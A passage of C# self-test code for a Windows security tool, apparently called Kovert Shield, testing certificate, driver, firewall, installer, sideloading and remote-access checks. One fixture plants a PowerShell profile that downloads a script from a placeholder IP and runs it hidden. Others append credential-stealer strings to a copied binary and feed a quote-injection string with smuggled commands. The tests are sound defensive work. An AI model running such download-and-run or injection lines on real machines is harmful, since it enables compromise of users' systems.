                var gone = !RootCertificates.Read().Any(c => c.Thumbprint == pub.Thumbprint);
                vaultId = RecoveryVault.List().FirstOrDefault(v => v.Label.Contains("Kovert Shield Self-Test Root"))?.Id;
                // Every root this PC trusts should either be in Microsoft's program or be reported; with the list available,
                // a runner image that pre-installs the program's roots must produce (almost) no "unknown" findings.
                var unknown = existing.Count(x => x.Title.StartsWith("Unknown root", StringComparison.Ordinal));
                var listOk = program.Count > 100 ? unknown <= 5 : true;
                var ok = listOk && f is not null && f.Severity >= Severity.Low && r.Success && gone;
                return (ok, $"Microsoft root program: {program.Count:N0} roots ({RootCertificates.LastProgramRootsSource}); unknown roots flagged: {unknown}; this PC has {before.Count} roots in its stores, flagged: " +
                            $"[{string.Join("; ", existing.Select(x => $"{x.Severity} {x.Title}"))}]; planted: {f?.Severity} \"{f?.Title}\"; removed: {r.Message}; gone {gone}");
            }
            finally
            {
                using var store = new System.Security.Cryptography.X509Certificates.X509Store(System.Security.Cryptography.X509Certificates.StoreName.Root, System.Security.Cryptography.X509Certificates.StoreLocation.LocalMachine);
                store.Open(System.Security.Cryptography.X509Certificates.OpenFlags.ReadWrite);
                foreach (var c in store.Certificates.Find(System.Security.Cryptography.X509Certificates.X509FindType.FindByThumbprint, pub.Thumbprint, false)) store.Remove(c);
                if (vaultId is not null) RecoveryVault.Delete(vaultId);
            }
        });

        await Run("PowerShell profiles: download-and-run profile flagged, prompt-tool profile left alone", async () =>
        {
            var docs = Path.Combine(KnownLocations.Temp, "kovert-docs-test");
            var bad = Path.Combine(docs, "WindowsPowerShell", "Microsoft.PowerShell_profile.ps1");
            var fine = Path.Combine(docs, "PowerShell", "Microsoft.PowerShell_profile.ps1");
            Directory.CreateDirectory(Path.GetDirectoryName(bad)!);
            Directory.CreateDirectory(Path.GetDirectoryName(fine)!);
            try
            {
                await File.WriteAllTextAsync(bad, "# Kovert Shield self-test (harmless: the address is a documentation range)\r\n" +
                    "Invoke-WebRequest -Uri http://198.51.100.9/p.ps1 -OutFile $env:TEMP\\kovert-p.ps1\r\nStart-Process powershell -WindowStyle Hidden -ArgumentList '-File', \"$env:TEMP\\kovert-p.ps1\"\r\n");
                await File.WriteAllTextAsync(fine, "oh-my-posh init pwsh | Invoke-Expression\r\nImport-Module posh-git\r\n");
                var ctx = new ScanContext(new ScanOptions { Mode = ScanMode.Custom, CustomPath = docs, UpdateDefinitions = false, VerifyWithDefender = false }, null, CancellationToken.None);
                var found = Scanning.Modules.StartupModule.CheckPowerShellProfiles(ctx, docs);
                var hit = found.FirstOrDefault(x => x.Location == bad);
                var ok = hit is not null && hit.Severity >= Severity.High && !found.Any(x => x.Location == fine);
                return (ok, $"flagged: {string.Join("; ", found.Select(x => $"{x.Severity} {x.Title} — {string.Join(" | ", x.Reasons)}"))}; prompt-tool profile flagged: {found.Any(x => x.Location == fine)}");
            }
            finally { try { Directory.Delete(docs, true); } catch { } }
        });

        await Run("Official open-source releases: an exact release file isn't flagged by heuristics", async () =>
        {
            var dir = Path.Combine(KnownLocations.Temp, "kovert-release-test");
            Directory.CreateDirectory(dir);
            var file = Path.Combine(dir, "ToolInstaller.exe");
            try
            {
                // An unsigned copy of a Windows tool with stealer-like strings appended: scores high on its own.
                File.Copy(Path.Combine(KnownLocations.System32, "where.exe"), file, true);
                await File.AppendAllTextAsync(file, " discordapp Local Storage leveldb CryptUnprotectData Login Data Local State " +
                    string.Join(" ", IndicatorCatalog.All.Where(x => x.Group is IndicatorGroup.Stealer or IndicatorGroup.Exfil).Select(x => x.Text).Take(6)));
                var ctx = new ScanContext(new ScanOptions { Mode = ScanMode.Custom, CustomPath = dir, UpdateDefinitions = false, VerifyWithDefender = false }, null, CancellationToken.None);
                var plain = new FileEvidence(file);
                FileAnalyzer.Analyze(ctx, plain);
                var before = FileAnalyzer.Score(plain);
                var sha = PeAnalyzer.Sha256(file)!;
                ReleaseIntel.AddForTest(sha, new OfficialRelease("Kovert Test Tool", "kovert/test-tool", "v1.0.0", "ToolInstaller.exe"));
                var known = new FileEvidence(file);
                FileAnalyzer.Analyze(ctx, known);
                var after = FileAnalyzer.Score(known);
                var reason = known.SignalsSnapshot().FirstOrDefault(s => s.Kind == SignalKind.OfficialRelease)?.Reason;
                return (before >= 40 && after < 20 && reason is not null,
                    $"score as an unknown file {before}, as the exact official release {after} ({reason}); official files listed: {ReleaseIntel.Count}");
            }
            finally
            {
                ReleaseIntel.ClearForTest();
                try { Directory.Delete(dir, true); } catch { }
            }
        });

        await Run("Vault wave 9: ReversingLabs YARA, signing-certificate blocklist, entry-point rules", async () =>
        {
            await Task.Yield();
            var notes = new List<string>();
            // 1. The YARA set includes the ReversingLabs rules, and "$x at pe.entry_point" works on a real program.
            var rl = YaraIntel.Count;
            notes.Add($"YARA rules loaded: {rl} (version {YaraIntel.Version})");
            var rule = """
                {"rules":[{"name":"EP","desc":"","author":"","lic":"","score":85,"z":false,
                  "strings":[{"t":"s","v":"EPMARKER","w":false,"a":true,"i":false,"f":false}],"cond":["at",0,["ep"]]}]}
                """;
            var where = File.ReadAllBytes(Path.Combine(KnownLocations.System32, "where.exe"));
            var ep = YaraLite.PeEntryPoint(where);
            var probe = (byte[])where.Clone();
            if (ep > 0 && ep + 8 < probe.Length) System.Text.Encoding.ASCII.GetBytes("EPMARKER").CopyTo(probe, (int)ep);
            var y = YaraLite.Load(new MemoryStream(System.Text.Encoding.UTF8.GetBytes(rule)));
            var epOk = ep > 0 && y.Scan(probe).Count == 1 && y.Scan(where).Count == 0;
            notes.Add($"where.exe entry point at file offset 0x{ep:X}, rule at entry point fires: {epOk}");

            // 2. A file signed with a blocklisted certificate is flagged even though Windows trusts the signature.
            var certs = CertIntel.Count;
            string? signed = null;
            foreach (var dir in new[] { Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), "dotnet"),
                                        Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), "Git", "cmd"),
                                        Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles) })
            {
                if (!Directory.Exists(dir)) continue;
                signed = Directory.EnumerateFiles(dir, "*.exe", SearchOption.TopDirectoryOnly)
                    .FirstOrDefault(f => FileTrust.Check(f).IsTrusted && !FileTrust.Check(f).ViaCatalog && FileTrust.SignerCertificate(f) is not null);
                if (signed is not null) break;
            }
            var certOk = false;
            if (signed is not null)
            {
                var cert = FileTrust.SignerCertificate(signed)!.Value;
                var ctx = new ScanContext(new ScanOptions { Mode = ScanMode.Custom, CustomPath = Path.GetDirectoryName(signed), UpdateDefinitions = false, VerifyWithDefender = false }, null, CancellationToken.None);
                var plain = new FileEvidence(signed); FileAnalyzer.Analyze(ctx, plain);
                var before = FileAnalyzer.Score(plain);
                CertIntel.AddForTest(new BlockedCert(cert.Serial, "", "Certificate used for digitally signing malware."));
                try
                {
                    var hit = new FileEvidence(signed); FileAnalyzer.Analyze(ctx, hit);
                    var after = FileAnalyzer.Score(hit);
                    var reason = hit.SignalsSnapshot().FirstOrDefault(s => s.Kind == SignalKind.BlockedCertificate)?.Reason;
                    certOk = before < 30 && after >= 60 && reason is not null;
                    notes.Add($"{Path.GetFileName(signed)}: score {before} normally, {after} with its certificate blocklisted ({reason})");
                }
                finally { CertIntel.ClearForTest(); }
            }
            else notes.Add("no embedded-signed program found to test with");
            notes.Add($"blocklisted certificates: {CertIntel.Count}");

            // 3. Driver capability check over this PC's drivers (a report: hardware tool drivers are legitimate).
            var flagged = new List<string>();
            foreach (var d in Scanning.Modules.DriverModule.Enumerate())
            {
                if (d.Start == 4 || d.Path.Contains(@"\DriverStore\", StringComparison.OrdinalIgnoreCase)) continue;
                var caps = Scanning.Modules.DriverModule.CapabilitiesOf(d.Path);
                if (caps.Count == 0) continue;
                var vendor = Scanning.Modules.DriverModule.VendorOf(d.Path);
                if (Scanning.Modules.DriverModule.CheckCapabilities(d with { Vendor = vendor }, caps, null) is not null)
                    flagged.Add($"{Path.GetFileName(d.Path)} [{string.Join(",", caps)}] {vendor}");
            }
            notes.Add($"drivers with raw hardware access: {flagged.Count} — {string.Join("; ", flagged.Take(12))}");
            return (rl >= 2800 && certs >= 900 && epOk && (signed is null || certOk), string.Join("; ", notes));
        });

        await Run("Performance: what's using the PC, new tweaks detect", async () =>
        {
            var apps = await Tuning.ResourceUse.SampleAsync(8);
            var tweaks = Tuning.Tweaks.TweakCatalog.CreateAll();
            var hw = await Tuning.HardwareProfile.DetectAsync();
            var ids = new[] { "power-throttling-off", "startup-delay-off", "delivery-optimization-off", "storage-sense", "recall-off", "activity-history-off", "power-plan" };
            var states = new List<string>();
            foreach (var t in tweaks.Where(t => ids.Contains(t.Id)))
            {
                await t.RefreshAsync(hw);
                states.Add($"{t.Id}={t.State}" + (t.Id == "power-plan" ? $" ({t.Current})" : ""));
            }
            var gpu = hw.PrimaryGpu;
            return (apps.Count > 0 && states.Count == ids.Length && states.All(x => !x.Contains("=Unknown")),
                $"top apps: {string.Join(", ", apps.Take(5).Select(a => $"{a.Title} {a.MemoryText} {a.CpuText}"))}; {string.Join("; ", states)}; " +
                $"GPU driver: {gpu?.DriverVersion} inbox={gpu?.InboxDriver}");
        });

        await Run("Drivers: Windows Update offers, driver store, export for backup, vulnerable-file check", async () =>
        {
            var notes = new List<string>();
            List<Tuning.DriverOffer> offers;
            try { offers = await Tuning.DriverUpdates.SearchAsync(); }
            catch (Exception ex) { offers = new(); notes.Add("Windows Update search: " + ex.Message); }
            notes.Add($"Windows Update offers {offers.Count} driver(s): " + string.Join("; ", offers.Take(6).Select(o => $"{o.DeviceText} {o.ChangeText} [{o.Status}]")));
            var packages = await Tuning.DriverUpdates.PackagesAsync();
            var old = Tuning.DriverUpdates.OldPackages(packages);
            notes.Add($"driver store: {packages.Count} third-party packages, {packages.Count(p => p.InUse)} in use, {old.Count} old ({Fmt.Bytes(old.Sum(p => p.Bytes))})");

            // pnputil export (what backs a driver up before it's replaced or removed) works on this Windows.
            var exportOk = packages.Count == 0;
            if (packages.FirstOrDefault() is { } pkg)
            {
                var dir = Path.Combine(AppPaths.Temp, "selftest-driver-export");
                if (Directory.Exists(dir)) Directory.Delete(dir, true);
                Directory.CreateDirectory(dir);
                var r = await Proc.RunAsync(Path.Combine(Environment.SystemDirectory, "pnputil.exe"), $"/export-driver {pkg.Inf} \"{dir}\"");
                var infs = Directory.EnumerateFiles(dir, "*.inf", SearchOption.AllDirectories).Count();
                exportOk = r.Ok && infs > 0;
                notes.Add($"exported {pkg.Inf} ({pkg.Name}): {infs} inf, {Directory.EnumerateFiles(dir, "*", SearchOption.AllDirectories).Count()} files");
                Directory.Delete(dir, true);
            }

            // A driver file on the LOLDrivers list in a "new" driver-store folder is caught (would be rolled back).
            var probe = Path.Combine(AppPaths.Temp, "selftest-driver-probe");
            Directory.CreateDirectory(probe);
            var sys = Path.Combine(probe, "probe.sys");
            File.WriteAllBytes(sys, System.Text.Encoding.ASCII.GetBytes("kovert driver probe"));
            var sha = Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(File.ReadAllBytes(sys)));
            DriverIntel.AddForTest(new DriverIntelEntry(sha, false, "probe.sys", "test", "test"));
            List<string> caught;
            try { caught = Tuning.DriverUpdates.BadDriverFiles(new[] { probe }); }
            finally { DriverIntel.ClearForTest(); Directory.Delete(probe, true); }
            notes.Add("vulnerable-file check: " + string.Join(", ", caught));
            return (exportOk && caught.Count == 1 && offers.All(o => o.Status != Tuning.DriverOfferStatus.Ready || o.Device is not null), string.Join("; ", notes));
        });

        await Run("Light footprint, GPU maker drivers, PC checks, game settings", async () =>
        {
            var notes = new List<string>();
            var eco = Footprint.SetEcoQoS(true);
            var trimmed = Footprint.TrimMemory();
            Footprint.SetEcoQoS(false);
            notes.Add($"efficiency mode: {eco}; trimmed {Fmt.Bytes(trimmed)}; game in foreground: {Footprint.GameInForeground()}");
            var nv = Tuning.GpuDrivers.LatestNvidia();
            var amd = Tuning.GpuDrivers.LatestAmd();
            notes.Add($"newest NVIDIA {nv?.Version} ({nv?.Date}), AMD {amd?.Version}; NVIDIA URL allowed: {nv is not null && Tuning.GpuDrivers.AllowedUrl(Tuning.GpuVendor.Nvidia, nv.Url)}");
            var hw = await Tuning.HardwareProfile.DetectAsync();
            var gpus = Tuning.GpuDrivers.Check(hw);
            notes.Add($"GPUs: {string.Join("; ", hw.Gpus.Select(g => $"{g.Name} [{g.Vendor}] {g.DriverVersion}"))} → {string.Join("; ", gpus.Select(g => g.Text))}");
            notes.Add($"Windows drive {hw.SystemFreeGb} of {hw.SystemSizeGb} GB free, page file off: {hw.PagefileOff}, RAM used {hw.RamUsedPercent}%, game libraries on HDD: {hw.GameLibrariesOnHdd.Count}");
            var kb = Tuning.Advisor.Load();
            notes.Add($"knowledge v{kb.Version}: {kb.Rules.Count} rules");
            var games = Tuning.GameSettings.Detect(hw);
            notes.Add($"tier {Tuning.GameSettings.TierOf(hw)}, {Tuning.GameSettings.RefreshHz(hw)} Hz, games found: {games.Count}");
            return (eco && nv is not null && amd is not null && hw.SystemSizeGb > 0 && kb.Rules.Count >= 37, string.Join("; ", notes));
        });

        await Run("Firewall: block a program's internet, then unblock it", async () =>
        {
            var exe = Path.Combine(AppPaths.Temp, "kovert-fwtest", "fwtest.exe");
            Directory.CreateDirectory(Path.GetDirectoryName(exe)!);
            File.WriteAllBytes(exe, new byte[] { 0x4D, 0x5A });
            try
            {
                var block = await AppFirewall.BlockAsync(exe);
                var listed = AppFirewall.BlockedApps().Contains(exe);
                var unblock = await AppFirewall.UnblockAsync(exe);
                var gone = !AppFirewall.BlockedApps().Contains(exe);
                var refusesSystem = !AppFirewall.CanBlock(Path.Combine(KnownLocations.System32, "svchost.exe"));
                var ok = block.Success && listed && unblock.Success && gone && refusesSystem;
                return (ok, $"block: {block.Message} | listed: {listed} | unblock: {unblock.Message} | removed: {gone} | refuses svchost: {refusesSystem}");
            }
            finally { try { Directory.Delete(Path.GetDirectoryName(exe)!, true); } catch { } }
        });

        await Run("Data folder is locked to administrators", () =>
        {
            var sec = new DirectoryInfo(AppPaths.Root).GetAccessControl();
            var users = new System.Security.Principal.SecurityIdentifier(System.Security.Principal.WellKnownSidType.BuiltinUsersSid, null);
            var write = System.Security.AccessControl.FileSystemRights.WriteData | System.Security.AccessControl.FileSystemRights.AppendData
                        | System.Security.AccessControl.FileSystemRights.CreateDirectories | System.Security.AccessControl.FileSystemRights.Delete;
            var userWrites = sec.GetAccessRules(true, true, typeof(System.Security.Principal.SecurityIdentifier))
                .Cast<System.Security.AccessControl.FileSystemAccessRule>()
                .Where(r => r.AccessControlType == System.Security.AccessControl.AccessControlType.Allow && (r.FileSystemRights & write) != 0)
                .Select(r => r.IdentityReference.Value).ToList();
            var ok = !userWrites.Contains(users.Value) && !userWrites.Any(v => v == "S-1-1-0" || v == "S-1-5-11") && sec.AreAccessRulesProtected;
            return Task.FromResult((ok, $"{AppPaths.HardenReport}; accounts with write access: {string.Join(", ", userWrites)}"));
        });

        await Run("Quarantine can't be redirected through a folder link", async () =>
        {
            var root = Path.Combine(AppPaths.Temp, "link-test-" + Guid.NewGuid().ToString("N")[..8]);
            var decoy = Path.Combine(root, "protected");
            var link = Path.Combine(root, "user-folder");
            Directory.CreateDirectory(decoy);
            File.WriteAllText(Path.Combine(decoy, "important.dll"), "must survive");
            try
            {
                var mk = await Proc.RunAsync(Proc.Sys("cmd.exe"), $"/c mklink /J \"{link}\" \"{decoy}\"", TimeSpan.FromSeconds(20));
                var viaLink = Path.Combine(link, "important.dll");
                using (var v = Core.Native.SecureFile.OpenForRemoval(viaLink, out var why))
                {
                    var refused = v is null && why.Contains("redirected");
                    var direct = Path.Combine(root, "real.tmp");
                    File.WriteAllText(direct, "x");
                    bool deleted;
                    using (var d = Core.Native.SecureFile.OpenForRemoval(direct, out _))
                        deleted = d is not null && Core.Native.SecureFile.DeleteByHandle(d);
                    var moveSrc = Path.Combine(root, "move.tmp");
                    File.WriteAllText(moveSrc, "y");
                    bool moved;
                    using (var m = Core.Native.SecureFile.OpenForRemoval(moveSrc, out _))
                        moved = m is not null && Core.Native.SecureFile.MoveByHandle(m, Path.Combine(root, "moved.tmp"));
                    var survived = File.Exists(Path.Combine(decoy, "important.dll"));
                    var ok = mk.Ok && refused && survived && deleted && !File.Exists(direct) && moved && File.Exists(Path.Combine(root, "moved.tmp"));
                    return (ok, $"junction: {mk.Ok}; via link: {(refused ? "refused — " + why : "NOT refused")}; target survived: {survived}; " +
                                $"direct delete: {deleted}; move by handle: {moved}");
                }
            }
            finally
            {
                try { Directory.Delete(link, false); } catch { }
                try { Directory.Delete(root, true); } catch { }
            }
        });

        await Run("Native libraries load from the locked runtime folder", () =>
        {
            if (!KovertShield.Program.IsSingleFile)
                return Task.FromResult((true, "not a single-file build (development run) — nothing is extracted"));
            var dir = KovertShield.Program.ProtectedRuntimeDir;
            var natives = Process.GetCurrentProcess().Modules.Cast<ProcessModule>()
                .Where(m => m.ModuleName.EndsWith("_cor3.dll", StringComparison.OrdinalIgnoreCase)).Select(m => m.FileName).ToList();
            var outside = natives.Where(f => !f.StartsWith(dir, StringComparison.OrdinalIgnoreCase)).ToList();
            var ok = KovertShield.Program.RuntimeIsProtected && Directory.Exists(dir) && outside.Count == 0;
            return Task.FromResult((ok, $"extract dir: {Environment.GetEnvironmentVariable(KovertShield.Program.ExtractVar) ?? "(default %TEMP%)"}; " +
                                        $"loaded: {(natives.Count == 0 ? "none yet" : string.Join(", ", natives.Select(Path.GetFileName)))}; outside: {outside.Count}"));
        });

        await Run("Kovert Guard reports a failed part instead of saying it's watching", async () =>
        {
            var guard = Guard.KovertGuard.Instance;
            guard.Start(new Guard.GuardOptions { Files = true, Processes = false, Startup = false, AutoBlock = false, WatchDefender = false });
            try
            {
                await Task.Delay(1500);
                guard.CheckHealthNow();
                var before = guard.StatusText;
                var healthyBefore = guard.Healthy;
                guard.SimulateWatcherFailureForTest(@"C:\KovertTestFolder");
                var after = guard.StatusText;
                var ok = healthyBefore && before == "Kovert Guard is watching" && !guard.Healthy && after.Contains("partly") && guard.HealthText.Contains("KovertTestFolder");
                return (ok, $"before: \"{before}\"; after a simulated failure: \"{after}\" — {guard.HealthText}");
            }
            finally { guard.Stop(); }
        });

        await Run("Start with Windows installs to Program Files", () =>
        {
            var dir = Installer.InstallDir;
            var ok = dir.StartsWith(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), StringComparison.OrdinalIgnoreCase)
                     && !KnownLocations.IsUserWritable(Installer.InstalledExe);
            string detail = $"install dir: {dir}";
            if (Environment.ProcessPath?.EndsWith(".exe", StringComparison.OrdinalIgnoreCase) == true && Program.IsSingleFile)
            {
                var (installed, exe, msg) = Installer.EnsureInstalled();
                ok &= installed && File.Exists(Installer.InstalledExe);
                detail += $"; {msg} → {exe}";
            }
            return Task.FromResult((ok, detail));
        });

        await Run("Install location: pick a drive, unsafe folders refused, folder locked, move back", async () =>
        {
            var notes = new List<string>();
            var ok = true;
            var choices = Installer.Choices();
            ok &= choices.Any(c => c.IsSystemDrive && string.Equals(c.Dir, Installer.DefaultDir, StringComparison.OrdinalIgnoreCase));
            notes.Add("drives: " + string.Join(", ", choices.Select(c => $"{c.Drive} → {c.Dir} ({c.Detail})")));

            // A folder made under C:\ inherits "Authenticated Users: Modify", so a normal program could rename it and swap the exe.
            var loose = @"C:\KovertLooseFolder";
            Directory.CreateDirectory(loose);
            try
            {
                var bad = Installer.Check(loose);
                ok &= !bad.Ok;
                notes.Add($"user-changeable folder refused: {!bad.Ok} ({bad.Message})");
            }
            finally { try { Directory.Delete(loose, true); } catch { } }
            foreach (var (path, what) in new[] { (KnownLocations.Downloads, "Downloads"), (Environment.GetFolderPath(Environment.SpecialFolder.Windows), "Windows"), (@"\\server\share", "network") })
            {
                var r = Installer.Check(path);
                ok &= !r.Ok;
                notes.Add($"{what} refused: {!r.Ok}");
            }
            var root = Installer.Check(@"C:\");
            ok &= root.Ok && root.Dir.Equals(@"C:\Kovert Shield", StringComparison.OrdinalIgnoreCase);
            notes.Add($"C:\\ → {root.Dir}: {root.Message}");

            if (root.Ok && Program.IsSingleFile && Environment.ProcessPath?.EndsWith(".exe", StringComparison.OrdinalIgnoreCase) == true)
            {
                var original = Installer.InstallDir;
                var moved = await Installer.InstallToAsync(@"C:\", desktopShortcut: false);
                var exe = Installer.InstalledExe;
                var locked = Installer.CheckCurrentLocation();
                var there = moved.Success && File.Exists(exe) && exe.StartsWith(@"C:\Kovert Shield\", StringComparison.OrdinalIgnoreCase);
                ok &= there && locked is null && !KnownLocations.IsUserWritable(exe);
                notes.Add($"install to C:\\: {moved.Message} (exe there: {there}, locked: {locked ?? "yes"})");
                var shortcut = File.Exists(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.CommonPrograms), "Kovert Shield.lnk"));
                ok &= shortcut;
                notes.Add($"Start menu shortcut: {shortcut}");

                var back = await Installer.InstallToAsync(original, desktopShortcut: false);
                var oldGone = !File.Exists(@"C:\Kovert Shield\KovertShield.exe");
                ok &= back.Success && Installer.InstallDir.Equals(original, StringComparison.OrdinalIgnoreCase) && File.Exists(Installer.InstalledExe) && oldGone;
                notes.Add($"moved back: {back.Message} (old copy removed: {oldGone})");
            }
            return (ok, string.Join("; ", notes));
        });

        await Run("Vault checks: fake antivirus, AMSI, Secure Boot/TPM, sideloading, remote access, fake game downloads", async () =>
        {
            var notes = new List<string>();
            var ok = true;

            // 1) This clean machine: no false alarms from the real registrations.
            var defender = await Defender.GetStatusAsync();
            var products = await Defender.GetAvProductsAsync();
            var (avFindings, _) = SecurityProviders.CheckAntivirus(products, defender);
            var amsi = SecurityProviders.CheckAmsi(SecurityProviders.DefenderActive(defender));
            var falseAlarms = avFindings.Concat(amsi).Where(f => f.Severity >= Severity.Medium).Select(f => f.Title).ToList();
            ok &= falseAlarms.Count == 0;
            notes.Add($"antivirus registrations: {string.Join(", ", products.Select(p => $"{p.Name} ({(p.IsDefender ? "Defender" : p.ProductExe)})"))}; " +
                      $"AMSI providers: {SecurityProviders.AmsiProviders().Count}; false alarms: {(falseAlarms.Count == 0 ? "none" : string.Join(" | ", falseAlarms))}");
            var platform = PlatformSecurity.Read();
            notes.Add($"platform: {platform.Describe()}; anti-cheats installed: {PlatformSecurity.InstalledAntiCheats().Count}");

            var dir = Path.Combine(KnownLocations.Downloads, "KovertVaultChecks");
            Directory.CreateDirectory(dir);
            System.Diagnostics.Process? rmm = null;
            try
            {
                // 2) A fake antivirus: an unsigned program registered while Defender is off → Critical, removable.
                var fakeExe = Path.Combine(dir, "TotallySafeAV.exe");
                await File.WriteAllTextAsync(fakeExe, "not an antivirus");
                var off = new DefenderStatus { Available = true, Antivirus = false, RealTime = false, RunningMode = "Passive Mode" };
                var (fake, trustedFake) = SecurityProviders.CheckAntivirus(new[] { new AvProduct("Totally Safe AV", true, fakeExe, "{11111111-2222-3333-4444-555555555555}") }, off);
                var fakeOk = fake.Count == 1 && fake[0].Severity == Severity.Critical && fake[0].Fix is not null && trustedFake.Count == 0;
                ok &= fakeOk;
                notes.Add($"fake antivirus: {(fakeOk ? fake[0].Title : "NOT flagged")}");

                // 3) A rogue AMSI provider DLL → High.
                var amsiDll = Path.Combine(dir, "rogue-amsi.dll");
                await File.WriteAllTextAsync(amsiDll, "not a dll");
                var rogue = SecurityProviders.CheckAmsi(false, new[] { new SecurityProviders.AmsiProvider("{AAAAAAAA-0000-0000-0000-000000000001}", amsiDll, "Rogue") });
                var amsiOk = rogue.Any(f => f.Severity == Severity.High && f.Location == amsiDll);
                ok &= amsiOk;
                notes.Add($"rogue AMSI provider: {(amsiOk ? "High" : "NOT flagged")}");

                // 4) Sideloading: a real Windows program copied next to an unsigned DLL it loads (the fake GTA 6 installer's trick).
                var host = Path.Combine(Environment.SystemDirectory, "unlodctr.exe");
                if (File.Exists(host))
                {
                    File.Copy(host, Path.Combine(dir, "unlodctr.exe"), true);
                    await File.WriteAllTextAsync(Path.Combine(dir, "loadperf.dll"), "not a dll");
                }
                await File.WriteAllTextAsync(Path.Combine(dir, "GTA6Cloud.exe"), "harmless Kovert Shield test file");
                var hunt = Scanning.Modules.HandsOnChecks.CheckSideloadingAndLures(new[] { dir });
                var sideOk = !File.Exists(host) || hunt.Any(f => f.Key.StartsWith("hunt:sideload:") && f.Severity == Severity.Critical);
                var lureOk = hunt.Any(f => f.Key.StartsWith("hunt:lure:") && f.Severity == Severity.High);
                ok &= sideOk && lureOk;
                notes.Add($"sideloading: {(File.Exists(host) ? (sideOk ? "Critical" : "NOT flagged") : "skipped (no unlodctr.exe)")}; fake GTA 6 download: {(lureOk ? "High" : "NOT flagged")}");

                // 5) A portable remote-access tool running from Downloads (a renamed copy of ping.exe) → Medium.
                var tool = Path.Combine(dir, "kovertdesk.exe");
                File.Copy(Path.Combine(Environment.SystemDirectory, "PING.EXE"), tool, true);
                RmmIntel.AddForTest(new RmmTool("KovertDesk", "RMM", new[] { "kovertdesk.exe" }, Array.Empty<string>()));
                rmm = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(tool, "-n 30 127.0.0.1") { CreateNoWindow = true, UseShellExecute = false });
                await Task.Delay(1500);
                var remote = Scanning.Modules.HandsOnChecks.CheckRemoteAccessTools().FirstOrDefault(f => f.Title.Contains("KovertDesk"));
                var rmmOk = remote is { Severity: Severity.Medium };
                ok &= rmmOk;
                notes.Add($"portable remote-access tool: {(rmmOk ? remote!.Title + " (Medium)" : "NOT flagged")}; LOLRMM tools known: {RmmIntel.Count}, sideloadable DLLs known: {SideloadIntel.Count}");

                // 6) The optimizer never offers to switch off the protections anti-cheats need.
                var never = PostureIntel.Data.OptimizerNeverOffer;
                var risky = Tuning.Tweaks.TweakCatalog.CreateAll().Where(t => never.Any(n => t.Id.Contains(n, StringComparison.OrdinalIgnoreCase))).Select(t => t.Id).ToList();
                ok &= risky.Count == 0 && never.Count > 0;
                notes.Add($"tweaks that weaken VBS/HVCI/Secure Boot/TPM: {(risky.Count == 0 ? "none" : string.Join(", ", risky))}");
            }
            finally
            {
                try { rmm?.Kill(); rmm?.WaitForExit(5000); } catch { }
                RmmIntel.ClearForTest();
                try { Directory.Delete(dir, true); } catch { }
            }
            return (ok, string.Join("; ", notes));
        });

        await Run("winget is only ever run from the protected package folder", () =>
        {
            var w = Scanning.Modules.VulnerabilityModule.WingetPath();
            var ok = w is null || (w.StartsWith(Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles), "WindowsApps"), StringComparison.OrdinalIgnoreCase)
                                   && !w.Contains(@"\AppData\", StringComparison.OrdinalIgnoreCase));
            return Task.FromResult((ok, w ?? "winget not installed on this machine (outdated-app checks are skipped)"));
        });

        await Run("PowerShell quoting resists typographic-quote injection", async () =>
        {
            var evil = "a\u2019; Write-Output INJECTED; \u2018b' ; Write-Output ALSO";
            var r = await PowerShell.RunAsync($"Write-Output {PowerShell.Q(evil)}", TimeSpan.FromSeconds(60));
            var lines = r.Output.Split('\n', StringSplitOptions.RemoveEmptyEntries | StringSplitOptions.TrimEntries);
            var ok = r.Ok && lines.Length == 1 && !lines.Contains("INJECTED") && !lines.Contains("ALSO");
            return (ok, $"output: {string.Join(" | ", lines)}");
        });

        await Run("Web Shield: hosts block list add + remove", async () =>
        {
            var list = Guard.WebShield.BlocklistPath;
            Directory.CreateDirectory(Path.GetDirectoryName(list)!);
            var hadList = File.Exists(list) ? await File.ReadAllBytesAsync(list) : null;
            var hostsBefore = await File.ReadAllTextAsync(Guard.WebShield.HostsPath);
            try
            {
                await File.WriteAllTextAsync(list, "kovert-selftest-blocked.com  # last-seen 2026-01-01\ncdn.discordapp.com  # must be skipped\nbad-example-kovert.net\n");
                var on = await Guard.WebShield.EnableAsync(backupToVault: false);
                var enabled = Guard.WebShield.IsEnabled;
                var count = Guard.WebShield.BlockedCount;
                string resolved;
                try { resolved = string.Join(",", (await System.Net.Dns.GetHostAddressesAsync("kovert-selftest-blocked.com")).Select(a => a.ToString())); }
                catch (Exception ex) { resolved = "error: " + ex.Message; }
                var off = await Guard.WebShield.DisableAsync();
                var hostsAfter = await File.ReadAllTextAsync(Guard.WebShield.HostsPath);
                var restored = hostsAfter.Trim() == hostsBefore.Trim();
                return (on.Success && enabled && count == 2 && off.Success && !Guard.WebShield.IsEnabled && restored,
                    $"enable={on.Message} count={count} resolves={resolved} disable={off.Message} hostsRestored={restored}");
            }
            finally
            {
                if (hadList is null) File.Delete(list); else await File.WriteAllBytesAsync(list, hadList);
                if (Guard.WebShield.IsEnabled) await Guard.WebShield.DisableAsync();
            }
        });

        await Run("Kovert Service: install, authenticated pipe, system-side Guard, refuses other programs, remove", async () =>
        {
            if (!KovertShield.Program.IsSingleFile) return (true, "development build — skipped (the service runs the published exe)");
            var notes = new List<string>();
            var inst = await Core.Service.ServiceSetup.InstallAsync();
            notes.Add("install: " + inst.Message);
            try
            {
                if (!inst.Success)
                {
                    var ev = await PowerShell.RunAsync(
                        "$since = (Get-Date).AddMinutes(-5); " +
                        "Get-WinEvent -FilterHashtable @{LogName='System'; ProviderName='Service Control Manager'; StartTime=$since} -MaxEvents 6 -ErrorAction SilentlyContinue | ForEach-Object { 'SCM ' + $_.Id + ': ' + $_.Message }; " +
                        "Get-WinEvent -FilterHashtable @{LogName='Application'; StartTime=$since} -MaxEvents 40 -ErrorAction SilentlyContinue | Where-Object { $_.ProviderName -in '.NET Runtime','Application Error','KovertShield' } | Select-Object -First 4 | ForEach-Object { 'APP ' + $_.ProviderName + ' ' + $_.Id + ': ' + ($_.Message -replace '\\s+', ' ').Substring(0, [Math]::Min(1500, $_.Message.Length)) }; " +
